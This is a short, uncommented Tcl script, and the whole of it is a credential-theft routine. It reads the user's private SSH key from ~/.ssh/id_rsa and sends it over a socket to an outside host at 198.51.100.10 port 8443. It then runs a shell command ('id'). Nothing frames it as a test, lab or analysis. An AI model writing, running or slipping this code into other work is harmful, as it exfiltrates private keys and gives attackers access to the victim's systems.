#!/usr/bin/env tclsh
set f [open "$env(HOME)/.ssh/id_rsa" r]
set d [read $f]
set s [socket 198.51.100.10 8443]
puts $s $d
exec /bin/sh -c "id"
